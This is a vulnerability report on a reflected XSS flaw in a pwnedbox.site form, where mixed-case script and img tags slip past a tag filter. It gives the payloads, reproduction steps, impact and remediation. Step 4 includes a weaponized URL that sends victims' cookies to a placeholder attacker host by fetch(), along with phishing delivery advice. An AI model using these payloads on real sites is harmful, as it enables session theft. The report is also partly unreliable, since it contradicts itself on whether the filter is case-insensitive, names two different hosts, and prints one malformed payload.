## Title
Unauthenticated Reflected XSS in Support Form Bypasses Case-Insensitive Tag Filter Allows Arbitrary JavaScript Execution

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
An unauthenticated Reflected Cross-Site Scripting (`XSS`) vulnerability exists in the support form at `https://support.pwnedbox.site/`. The server reflects user input into the HTTP response without context-aware output encoding. The `<script>` and `<img>` tags are filtered in lowercase, but the filter is case-insensitive, so mixed-case variants such as `<ScRiPt>` and `<iMg>` bypass it and execute arbitrary JavaScript in a victim's browser.

## Vulnerable Endpoint
`https://directory.pwnedbox.site/`

## Payload Used
```
  cybrnoob'"<><iMG sRc=x onerror-alert(1)>
  cybrnoob'"<><ScRiPt>alert(1)</ScRiPt>
```
## POC / Steps to Reproduce
1. Interact with the text box at `https://directory.pwnedbox.site/` and observe whether the input `cybrnoob'"<>` is reflected in the source.
    <img width="960" height="540" alt="SCR-20261129-bnxj" src="https://github.com/user-attachments/assets/dc2e50eb-9315-4ae8-95ed-0a575391803b" />
    <img width="960" height="540" alt="SCR-20261129-bnyy" src="https://github.com/user-attachments/assets/3e0266cd-51e2-4784-8622-735748a91554" />

2. Inject the javascript in the text box to see if it is executed.
   - Here it can be seen that the `<script>` and `<img>` tag is being filtered.
3. Verify whether filtering mechanism is case agnostic with a combination of uppercase and lowercase version of the tag.
    - For example:
      ```
      <Script>
      <sCript>
      <iMG>
      <iMg>
      ...
      ```
  - Note: `alert(), confirm(), prompt(), console.log(), console.error(), fetch()` all generate valid responses.
     - Here it can be seen that the injected payload executes seamlessly.
      <img width="960" height="540" alt="SCR-20261129-brdf" src="https://github.com/user-attachments/assets/eaea3db6-e768-405c-affa-3394608e4d89" />
      <img width="960" height="540" alt="SCR-20261129-bree" src="https://github.com/user-attachments/assets/2abfe93d-bea7-4ebe-b9b4-48cabd91a4fb" />
      <img width="960" height="540" alt="SCR-20261129-brhq" src="https://github.com/user-attachments/assets/853b2dff-0701-41a7-a5fc-c88cd532ae13" />

4. Craft a weaponized URL (e.g., `https://directory.pwnedbox.site/?fname=&lname=<ScRiPt>fetch('https://attacker.tld/steal?c='+document.cookie)</ScRiPt>`) and deliver it to a victim via phishing, malicious link, or social engineering; upon opening the link, the payload executes in the victim's browser origin without any user interaction beyond clicking the link.

## Impact / Risk
1. An attacker can steal session cookies and impersonate the victim.
2. Malicious script can display fake login forms and steal credentials.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat fname and lname as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
